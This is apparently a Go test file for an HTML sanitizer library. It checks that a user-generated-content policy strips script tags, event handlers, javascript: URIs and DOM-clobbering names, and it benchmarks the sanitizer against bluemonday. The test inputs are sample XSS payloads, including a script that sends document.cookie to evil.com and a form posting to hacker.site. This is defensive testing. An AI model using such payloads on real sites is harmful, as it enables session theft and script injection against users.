package policies_test

import (
	"bufio"
	"io"
	"strings"
	"testing"

	_ "embed"

	"github.com/empijei/go-html-sanitizer/policies"
	"github.com/empijei/go-html-sanitizer/sanitize"
	"github.com/empijei/tst"
	"github.com/microcosm-cc/bluemonday"
)

var inMisc = `<div id="main-content" onclick="stealSessionCookies()">
  <b>This is safe bold text</b><br>
  
  <script type="text/javascript">
    fetch('http://evil.com/log?c=' + document.cookie);
  </script>

  <img src="https://example.com/valid-image.jpg" onload="alert('XSS 1')" alt="A standard 10 cm x 10 cm image">

  <img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' 
          viewBox='0 0 96 96'><rect id='USED' width='50%' height='50%' 
          stroke='red'/><use href='%23USED' x='24' y='24'/></svg>"/>

  <img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAUA
          AAAFCAYAAACNbyblAAAAHElEQVQI12P4//8/w38GIAXDIBKE0DHxgljNBAAO
          9TXL0Y4OHwAAAABJRU5ErkJggg==" alt="Red dot">
  
  <img src="javascript:alert('XSS 2')" alt="Malicious source">

  <table border="1" background="javascript:alert('XSS 3')" onmouseover="crashBrowser()">
    <tr>
      <td>Standard cell</td>
      <td>
        <iframe src="http://malware.site/hidden"></iframe>
        Hidden iframe text
      </td>
    </tr>
  </table>

  <ul style="list-style-type: square; background-image: url('javascript:alert(4)')">
    <li>Item one with a <a href="javascript:void(0)" onfocus="alert('XSS 5')">Bad Link</a></li>
    <li>Item two with an <object data="malware.swf"></object></li>
  </ul>

  <form action="http://hacker.site" method="POST">
    Please enter your data: <input type="text" name="secret_data" value="hidden payload">
  </form>

  <custom-element funky-attr="executeBadStuff()">
    Text inside an unknown, unallowed tag.
  </custom-element>
</div>`

func TestBase(t *testing.T) {
	a := tst.Go(t)
	b := policies.Base()
	b.Allow["a"] = sanitize.Attributes{"href": sanitize.AnyValue}
	p := a.Do(b.Build())
	// Base discards script/style/template subtrees and validates URIs out of the box.
	got := p.SanitizeString(`<script>secret()</script><style>body{}</style><template><a href="https://evil.com">x</a></template><a href="javascript:void(0)">bad</a><a href="https://example.com">ok</a>`)
	a.Is(`<a>bad</a><a href="https://example.com">ok</a>`, got)
}

func TestUGC(t *testing.T) {
	a := tst.Go(t)
	ugcp := a.Do(policies.UserGeneratedContent().Build())
	got := ugcp.SanitizeString(inMisc)
	want := `<div id="user-content-main-content">
<b>This is safe bold text</b><br/>
<img src="https://example.com/valid-image.jpg" alt="A standard 10 cm x 10 cm image" crossorigin="anonymous"/>
<img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAUA
AAAFCAYAAACNbyblAAAAHElEQVQI12P4//8/w38GIAXDIBKE0DHxgljNBAAO
9TXL0Y4OHwAAAABJRU5ErkJggg==" alt="Red dot" crossorigin="anonymous"/>
<table>
<tbody><tr>
<td>Standard cell</td>
<td>
Hidden iframe text
</td>
</tr>
</tbody></table>
<ul>
<li>Item one with a Bad Link</li>
<li>Item two with an </li>
</ul>
Please enter your data: 
Text inside an unknown, unallowed tag.
</div>
`
	a.Is(want, stripWhitespace(got))
}

func TestUGCGeneratedPayloads(t *testing.T) {
	a := tst.Go(t)
	b := policies.UserGeneratedContent()
	b.ModifyAttributes = nil
	b.Must = nil
	ugcp := a.Do(b.Build())

	t.Run("simple onerror", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<img src=x onerror="alert(1)">`)
		a.Is(`<img src="x"/>`, got)
	})

	t.Run("javascript protocol in href", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<a href="javascript:alert(1)">Click me</a>`)
		a.Is(`<a>Click me</a>`, got)
	})

	t.Run("script tag removal", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<script>alert(1)</script>`)
		a.Is(``, got)
	})

	t.Run("svg onload", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<svg/onload=alert(1)>`)
		a.Is(``, got)
	})

	t.Run("encoded javascript protocol", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<a href="&#106;avascript:alert(1)">Click</a>`)
		a.Is(`<a>Click</a>`, got)
	})

	t.Run("malformed tag", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<img src=x onerror=alert(1) //`)
		a.Is(``, got)
	})

	t.Run("onclick handler", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<div utton onclick="alert(1)">Click</div>)`)
		a.Is(`<div>Click</div>)`, got)
	})
}

func TestUGCCriticalRegressions(t *testing.T) {
	a := tst.Go(t)
	ugcp := a.Do(policies.UserGeneratedContent().Build())

	t.Run("duplicate rel attributes cannot bypass rel enforcement", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<a href="https://example.com" rel="opener" rel="x">link</a>`)
		a.Is(`<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`, got)
	})

	t.Run("invalid or malformed rel values cannot strip required defaults", func(t *testing.T) {
		t.Parallel()
		cases := []struct {
			name string
			in   string
			want string
		}{
			{
				name: "unknown token",
				in:   `<a href="https://example.com" rel="invalid">link</a>`,
				want: `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "whitespace only",
				in:   `<a href="https://example.com" rel="   ">link</a>`,
				want: `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "opener token stripped",
				in:   `<a href="https://example.com" rel="opener">link</a>`,
				want: `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "mixed valid and invalid tokens",
				in:   `<a href="https://example.com" rel="  external invalid NOFOLLOW  ">link</a>`,
				want: `<a href="https://example.com" rel="external NOFOLLOW noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "excessive repeated tokens",
				in:   `<a href="https://example.com" rel="` + strings.Repeat("external ", 40) + `">link</a>`,
				want: `<a href="https://example.com" rel="external nofollow noreferrer ugc" target="_blank">link</a>`,
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				a := tst.Go(t)
				a.Is(tc.want, ugcp.SanitizeString(tc.in))
			})
		}
	})

	t.Run("duplicate href and target attributes respect first attribute", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<a href="https://example.com" href="/relative">ext</a>`)
		a.Is(`<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">ext</a>`, got)

		got = ugcp.SanitizeString(`<a href="/relative" href="https://example.com">rel</a>`)
		a.Is(`<a href="/relative" rel="nofollow noreferrer ugc">rel</a>`, got)

		got = ugcp.SanitizeString(`<a href="https://example.com" target="_top" target="_self">ext</a>`)
		a.Is(`<a href="https://example.com" target="_blank" rel="nofollow noreferrer ugc">ext</a>`, got)
	})

	t.Run("svg void element with children does not wipe document", func(t *testing.T) {
		a := tst.Go(t)
		got := ugcp.SanitizeString(`<p>before</p><svg><wbr>x</wbr></svg><p>after</p>`)
		a.Is(`<p>before</p><p>after</p>`, got)

		// <br> is an HTML5 foreign-content breakout tag, so it closes <svg> and renders in HTML.
		got = ugcp.SanitizeString(`<p>before</p><svg><br>x</br></svg><p>after</p>`)
		a.Is(`<p>before</p><br/>x<br/><p>after</p>`, got)
	})
}

func TestUGCHighRegressions(t *testing.T) {
	a := tst.Go(t)
	ugcp := a.Do(policies.UserGeneratedContent().Build())

	t.Run("protocol-relative and whitespace-padded URLs rejected", func(t *testing.T) {
		a := tst.Go(t)
		a.Is(`link`, ugcp.SanitizeString(`<a href="//example.com/path">link</a>`))
		a.Is(`link`, ugcp.SanitizeString(`<a href="///example.com/path">link</a>`))
		a.Is(`link`, ugcp.SanitizeString(`<a href="  https://example.com/path  ">link</a>`))
		a.Is(`link`, ugcp.SanitizeString(`<a href="&#9;https://example.com/path">link</a>`))
		a.Is(``, ugcp.SanitizeString(`<img src="//example.com/img.png">`))
		a.Is(`<a href="/local/path" rel="nofollow noreferrer ugc">ok</a>`, ugcp.SanitizeString(`<a href="/local/path">ok</a>`))
	})

	t.Run("DOM clobbering IDs and map names are prefixed idempotently", func(t *testing.T) {
		a := tst.Go(t)
		in := `<a id="location" href="https://example.com">x</a><map name="cookie"><area href="https://example.com" shape="default"></map><img src="https://example.com/a.png" usemap="#cookie"><table><tbody><tr><th id="h1">H</th><td headers="h1">D</td></tr></tbody></table>`
		first := ugcp.SanitizeString(in)
		want := `<a href="https://example.com" id="user-content-location" rel="nofollow noreferrer ugc" target="_blank">x</a><map name="user-content-cookie"><area href="https://example.com" shape="default" rel="nofollow noreferrer ugc" target="_blank"/></map><img src="https://example.com/a.png" usemap="#user-content-cookie" crossorigin="anonymous"/><table><tbody><tr><th id="user-content-h1">H</th><td headers="user-content-h1">D</td></tr></tbody></table>`
		a.Is(want, first)
		// Second pass must be idempotent (no double prefix).
		a.Is(want, ugcp.SanitizeString(first))
	})

	t.Run("UserGeneratedContent builders do not share mutable inner maps", func(t *testing.T) {
		a := tst.Go(t)
		b1 := policies.UserGeneratedContent()
		b2 := policies.UserGeneratedContent()

		// Mutate b1's global and image attribute maps aggressively.
		b1.Allow[sanitize.AllTags]["data-custom"] = sanitize.AnyValue
		b1.Allow["img"]["data-img"] = sanitize.AnyValue
		delete(b1.Allow, "a")
		delete(b1.Allow, "img")

		p1 := a.Do(b1.Build())
		p2 := a.Do(b2.Build())

		// Deleting tags from b1.Allow disables them even though they remain in b1.Must.
		a.Is(`link`, p1.SanitizeString(`<a href="https://example.com">link</a><img src="https://example.com/a.png">`))

		// p2 must remain completely unaffected.
		got := p2.SanitizeString(`<p data-custom="x">hi</p><img src="https://example.com/a.png" data-img="y">`)
		a.Is(`<p>hi</p><img src="https://example.com/a.png" crossorigin="anonymous"/>`, got)
	})

	t.Run("modifier helpers auto-allow enforced attributes", func(t *testing.T) {
		a := tst.Go(t)
		b := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{
				"iframe": {"src": sanitize.AnyValue, "srcdoc": sanitize.AnyValue},
				"video":  {"src": sanitize.AnyValue},
			},
			URIs: policies.NewURIs(),
		}
		// Notice "sandbox" and "crossorigin" were not manually added to Allow.
		policies.AddIFrameSandbox(b, policies.SandboxAllowForms)
		policies.AddAttributeCrossOrigin(b)
		p := a.Do(b.Build())

		got := p.SanitizeString(`<iframe src="https://example.com" srcdoc="<b>x</b>"></iframe><video src="https://example.com/v.mp4"></video>`)
		a.Is(`<iframe src="https://example.com" sandbox="allow-forms"></iframe><video src="https://example.com/v.mp4" crossorigin="anonymous"></video>`, got)
	})

	t.Run("meter accepts decimal floats and rejects unicode numerals", func(t *testing.T) {
		a := tst.Go(t)
		a.Is(`<meter value="0.5"></meter>`, ugcp.SanitizeString(`<meter value="0.5"></meter>`))
		a.Is(`<meter></meter>`, ugcp.SanitizeString(`<meter value="Ⅻ"></meter>`))
	})

	t.Run("AddIFrameSandbox and AddAttributeCrossOrigin fail closed regardless of call order", func(t *testing.T) {
		a := tst.Go(t)
		b := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{},
			URIs:  policies.NewURIs(),
		}
		// Called BEFORE adding tags to b.Allow.
		policies.AddIFrameSandbox(b)
		policies.AddAttributeCrossOrigin(b)
		// Tags are NOT enabled merely by calling modifier helpers.
		pBefore := a.Do(b.Build())
		a.Is(``, pBefore.SanitizeString(`<iframe src="https://example.com"></iframe><img src="https://example.com/a.png">`))

		// Now enable tags without mentioning "sandbox" or "crossorigin".
		b.Allow["iframe"] = sanitize.Attributes{"src": sanitize.AnyValue}
		b.Allow["img"] = sanitize.Attributes{"src": sanitize.AnyValue}
		pAfter := a.Do(b.Build())
		a.Is(`<iframe src="https://example.com" sandbox=""></iframe><img src="https://example.com/a.png" crossorigin="anonymous"/>`,
			pAfter.SanitizeString(`<iframe src="https://example.com"></iframe><img src="https://example.com/a.png">`))

		// Tightening sandbox when an older sandbox filter already existed must not strip sandbox.
		b2 := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{
				"iframe": {
					"src":     sanitize.AnyValue,
					"sandbox": func(v string) bool { return v == "allow-forms" },
				},
			},
			URIs: policies.NewURIs(),
		}
		policies.AddIFrameSandbox(b2)
		p2 := a.Do(b2.Build())
		a.Is(`<iframe src="https://example.com" sandbox=""></iframe>`,
			p2.SanitizeString(`<iframe src="https://example.com" sandbox="allow-forms"></iframe>`))
	})

	t.Run("AddAttributeRel with custom values and AddAttributeTarget on mailto", func(t *testing.T) {
		a := tst.Go(t)
		b := policies.UserGeneratedContent()
		policies.AddAttributeRel(b, "custom-rel")
		p := a.Do(b.Build())
		a.Is(`<a href="https://example.com" rel="nofollow noreferrer ugc custom-rel" target="_blank">x</a>`,
			p.SanitizeString(`<a href="https://example.com" rel="opener">x</a>`))
		// mailto: links must not get target="_blank".
		a.Is(`<a href="mailto:user@example.com" rel="nofollow noreferrer ugc custom-rel">mail</a>`,
			p.SanitizeString(`<a href="mailto:user@example.com">mail</a>`))

		// Space-separated and blank vals must be tokenized and deduplicated cleanly.
		bSpace := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{"a": {"href": sanitize.AnyValue}},
			URIs:  policies.NewURIs(),
		}
		policies.AddAttributeRel(bSpace, "nofollow  custom-tok", "  ", "NOFOLLOW")
		pSpace := a.Do(bSpace.Build())
		a.Is(`<a href="https://example.com" rel="nofollow custom-tok">x</a>`,
			pSpace.SanitizeString(`<a href="https://example.com" rel="nofollow">x</a>`))

		// Blank-only vals fall back to default rel tokens.
		bBlank := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{"a": {"href": sanitize.AnyValue}},
			URIs:  policies.NewURIs(),
		}
		policies.AddAttributeRel(bBlank, "", "   ")
		pBlank := a.Do(bBlank.Build())
		a.Is(`<a href="https://example.com" rel="nofollow noreferrer ugc">x</a>`,
			pBlank.SanitizeString(`<a href="https://example.com">x</a>`))

		// Built policy must not read or race with original builder's maps during Sanitize.
		base := policies.UserGeneratedContent()
		built := a.Do(base.Build())
		done := make(chan struct{})
		go func() {
			defer close(done)
			for range 100 {
				base.Allow["a"]["rel"] = sanitize.AnyValue
				delete(base.Allow["a"], "rel")
			}
		}()
		for range 100 {
			got := built.SanitizeString(`<a href="https://example.com" rel="external opener">x</a>`)
			a.Is(`<a href="https://example.com" rel="external nofollow noreferrer ugc" target="_blank">x</a>`, got)
		}
		<-done
	})

	t.Run("AddAttributeRel does not widen link/a rel and works regardless of call order", func(t *testing.T) {
		a := tst.Go(t)
		// Enabling <link href> without an explicit "rel" rule and calling AddAttributeRel
		// must NOT allow attacker-controlled rel="stylesheet" or rel="preload".
		bLink := policies.Base()
		bLink.Allow["link"] = sanitize.Attributes{"href": sanitize.AnyValue}
		policies.AddAttributeRel(bLink)
		pLink := a.Do(bLink.Build())
		a.Is(`<link href="https://evil.example/a.css" rel="nofollow noreferrer ugc"/>`,
			pLink.SanitizeString(`<link href="https://evil.example/a.css" rel="stylesheet preload">`))

		// Calling AddAttributeRel and AddAttributeTarget BEFORE enabling tags in b.Allow
		// must still allow and enforce rel and target without implicitly enabling tags.
		bOrder := policies.Base()
		policies.AddAttributeRel(bOrder)
		policies.AddAttributeTarget(bOrder)
		pBefore := a.Do(bOrder.Build())
		a.Is(`x`, pBefore.SanitizeString(`<a href="https://example.com">x</a>`))

		bOrder.Allow["a"] = sanitize.Attributes{"href": sanitize.AnyValue}
		pAfter := a.Do(bOrder.Build())
		a.Is(`<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">x</a>`,
			pAfter.SanitizeString(`<a href="https://example.com" rel="stylesheet external">x</a>`))
		a.Is(`<a href="/local" rel="nofollow noreferrer ugc">x</a>`,
			pAfter.SanitizeString(`<a href="/local" target="_top">x</a>`))

		// Tightening b.Allow["a"]["rel"] after AddAttributeRel must not silently strip
		// required rel tokens on valid links, and must fail closed on rejected tokens.
		bTight := policies.UserGeneratedContent()
		bTight.Allow["a"]["rel"] = func(v string) bool { return v == "external" }
		pTight := a.Do(bTight.Build())
		a.Is(`<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">ok</a>`,
			pTight.SanitizeString(`<a href="https://example.com">ok</a>`))
		a.Is(`<a href="https://example.com" rel="external nofollow noreferrer ugc" target="_blank">ok</a>`,
			pTight.SanitizeString(`<a href="https://example.com" rel="external">ok</a>`))
		// "author" was accepted by UGC's initial snapshot but rejected by tightened Allow;
		// Must fails closed instead of emitting an unprotected <a> without rel.
		a.Is(`blocked`,
			pTight.SanitizeString(`<a href="https://example.com" rel="author">blocked</a>`))
	})

	t.Run("PrefixIDs covers all DOM-clobbering name tags and underscore prefixes", func(t *testing.T) {
		a := tst.Go(t)
		b := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{
				"a":        {"name": sanitize.AnyValue},
				"img":      {"src": sanitize.AnyValue, "name": sanitize.AnyValue},
				"form":     {"name": sanitize.AnyValue},
				"iframe":   {"src": sanitize.AnyValue, "name": sanitize.AnyValue},
				"object":   {"name": sanitize.AnyValue},
				"embed":    {"name": sanitize.AnyValue},
				"input":    {"name": sanitize.AnyValue},
				"button":   {"name": sanitize.AnyValue},
				"select":   {"name": sanitize.AnyValue},
				"textarea": {"name": sanitize.AnyValue},
				"fieldset": {"name": sanitize.AnyValue},
				"output":   {"name": sanitize.AnyValue},
			},
			URIs: policies.NewURIs(),
		}
		policies.PrefixIDs(b, "uc_")
		p := a.Do(b.Build())
		got := p.SanitizeString(`<a name="loc">a</a><img src="https://example.com/a.png" name="cookie"><form name="f"><input name="action"><button name="submit">b</button><select name="elements"></select><textarea name="t"></textarea><fieldset name="fs"></fieldset><output name="o"></output></form><iframe src="https://example.com" name="fr"></iframe><object name="o"></object><embed name="e">`)
		a.Is(`<a name="uc_loc">a</a><img src="https://example.com/a.png" name="uc_cookie"/><form name="uc_f"><input name="uc_action"/><button name="uc_submit">b</button><select name="uc_elements"></select><textarea name="uc_t"></textarea><fieldset name="uc_fs"></fieldset><output name="uc_o"></output></form><iframe src="https://example.com" name="uc_fr"></iframe><object name="uc_o"></object><embed name="uc_e"/>`, got)

		// Underscore prefix must remain compatible with UserGeneratedContent map.name and td.headers.
		ub := policies.UserGeneratedContent()
		ub.ModifyAttributes = nil
		policies.PrefixIDs(ub, "uc_")
		u := a.Do(ub.Build())
		got = u.SanitizeString(`<map name="m1"></map><table><tbody><tr><td headers="h1">x</td></tr></tbody></table>`)
		a.Is(`<map name="uc_m1"></map><table><tbody><tr><td headers="uc_h1">x</td></tr></tbody></table>`, got)
	})

	t.Run("modifier helpers handle nil builder without panicking", func(t *testing.T) {
		t.Parallel()
		policies.AddIFrameSandbox(nil)
		policies.AddAttributeCrossOrigin(nil)
		policies.AddAttributeTarget(nil)
		policies.AddAttributeRel(nil)
		policies.PrefixIDs(nil, "x-")
	})

	t.Run("table span attributes reject negative and unbounded integers", func(t *testing.T) {
		a := tst.Go(t)
		a.Is(`<table><tbody><tr><td colspan="2" rowspan="3">x</td></tr></tbody></table>`,
			ugcp.SanitizeString(`<table><tbody><tr><td colspan="2" rowspan="3">x</td></tr></tbody></table>`))
		a.Is(`<table><tbody><tr><td>x</td></tr></tbody></table>`,
			ugcp.SanitizeString(`<table><tbody><tr><td colspan="-1" rowspan="999999">x</td></tr></tbody></table>`))
	})

	t.Run("Allow* builder functions return fresh independent maps", func(t *testing.T) {
		a := tst.Go(t)
		imgsA := policies.AllowImages()
		imgsA["img"]["extra"] = sanitize.AnyValue
		imgsB := policies.AllowImages()
		_, leaked := imgsB["img"]["extra"]
		a.Is(false, leaked)

		r1 := policies.DefaultRemove()
		delete(r1, "script")
		r2 := policies.DefaultRemove()
		_, hasScript := r2["script"]
		a.Is(true, hasScript)
	})
}

func BenchmarkUGC_Sanitize(b *testing.B) {
	ugcp, err := policies.UserGeneratedContent().Build()
	if err != nil {
		b.Fatal(err)
	}
	in := strings.NewReader(inMisc)
	b.ResetTimer()
	for b.Loop() {
		got := ugcp.Sanitize(io.Discard, in)
		_ = got
		in.Reset(inMisc)
	}
}

func stripWhitespace(input string) string {
	var result strings.Builder
	scanner := bufio.NewScanner(strings.NewReader(input))
	for scanner.Scan() {
		line := strings.TrimLeft(scanner.Text(), " \n\t\v\f\r")
		if line == "" {
			continue
		}
		result.WriteString(line)
		result.WriteRune('\n')
	}

	return result.String()
}

func TestAttributeModifiers(t *testing.T) {
	a := tst.Go(t)
	b := &sanitize.PolicyBuilder{
		Allow: sanitize.Filter{
			"iframe": {"src": sanitize.AnyValue, "sandbox": sanitize.AnyValue},
			"a":      {"href": sanitize.AnyValue, "rel": sanitize.AnyValue, "target": sanitize.AnyValue},
		},
		URIs: policies.NewURIs(),
	}

	policies.AddIFrameSandbox(b, policies.SandboxAllowForms)
	policies.AddAttributeRel(b)
	policies.AddAttributeTarget(b)
	p := a.Do(b.Build())

	in := `<a href="https://trusted.dev/1" rel="custom noopener noreferrer">text</a>
<a href="https://trusted.dev/2" target="bad">text</a>
<iframe src="https://alsotrusted.org/3" sandbox="allow-downloads"></iframe>
<iframe src="https://alsotrusted.org/4"></iframe>
<iframe src="https://alsotrusted.org/5" sandbox="allow-forms"></iframe>
`
	got := p.SanitizeString(in)
	want := `<a href="https://trusted.dev/1" rel="custom noopener noreferrer nofollow ugc" target="_blank">text</a>
<a href="https://trusted.dev/2" target="_blank" rel="nofollow noreferrer ugc">text</a>
<iframe src="https://alsotrusted.org/3" sandbox="allow-forms"></iframe>
<iframe src="https://alsotrusted.org/4" sandbox="allow-forms"></iframe>
<iframe src="https://alsotrusted.org/5" sandbox="allow-forms"></iframe>
`
	a.Is(want, stripWhitespace(got))
}

var (
	//go:embed testdata/html.spec.whatwg.org_index.html
	massiveHTML string
	//go:embed testdata/thebestmotherfucking.website_index.html
	mediumHTML string
	//go:embed testdata/generated.html
	smallHTML string
)

func BenchmarkReal(b *testing.B) {
	realBenchmark := func(b *testing.B, subj func(io.Reader), src string) {
		b.SetBytes(int64(len(src)))
		b.ReportAllocs()
		b.ResetTimer()
		in := strings.NewReader(src)
		for b.Loop() {
			subj(in)
			in.Reset(src)
		}
		b.StopTimer()
		msPerOp := float64(b.Elapsed().Milliseconds()) / float64(b.N)
		b.ReportMetric(msPerOp, "ms/op")
	}

	b.Run("large", func(b *testing.B) {
		ugcp, err := policies.UserGeneratedContent().Build()
		if err != nil {
			b.Fatal(err)
		}
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.Sanitize(io.Discard, in)
		}, massiveHTML)
	})

	b.Run("large BM", func(b *testing.B) {
		ugcp := bluemonday.UGCPolicy()
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.SanitizeReaderToWriter(in, io.Discard)
		}, massiveHTML)
	})

	b.Run("medium", func(b *testing.B) {
		ugcp, err := policies.UserGeneratedContent().Build()
		if err != nil {
			b.Fatal(err)
		}
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.Sanitize(io.Discard, in)
		}, mediumHTML)
	})

	b.Run("medium BM", func(b *testing.B) {
		ugcp := bluemonday.UGCPolicy()
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.SanitizeReaderToWriter(in, io.Discard)
		}, mediumHTML)
	})

	b.Run("small", func(b *testing.B) {
		ugcp, err := policies.UserGeneratedContent().Build()
		if err != nil {
			b.Fatal(err)
		}
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.Sanitize(io.Discard, in)
		}, smallHTML)
	})

	b.Run("small BM", func(b *testing.B) {
		ugcp := bluemonday.UGCPolicy()
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.SanitizeReaderToWriter(in, io.Discard)
		}, smallHTML)
	})
}
